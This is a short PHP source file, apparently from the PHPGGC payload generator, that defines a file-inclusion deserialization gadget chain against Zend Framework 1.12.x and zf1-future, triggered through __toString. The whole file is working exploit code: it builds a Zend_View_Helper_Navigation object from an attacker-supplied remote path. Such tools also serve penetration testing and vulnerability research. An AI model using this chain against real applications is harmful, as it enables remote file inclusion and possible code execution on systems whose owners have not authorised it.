<?php

namespace GadgetChain\ZendFramework;

class FI1 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '1.12.0 <= 1.12.20, zf1-future <= 1.28.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';

    public function generate(array $parameters)
    {
        return new \Zend_View_Helper_Navigation($parameters['remote_path']);
    }
}
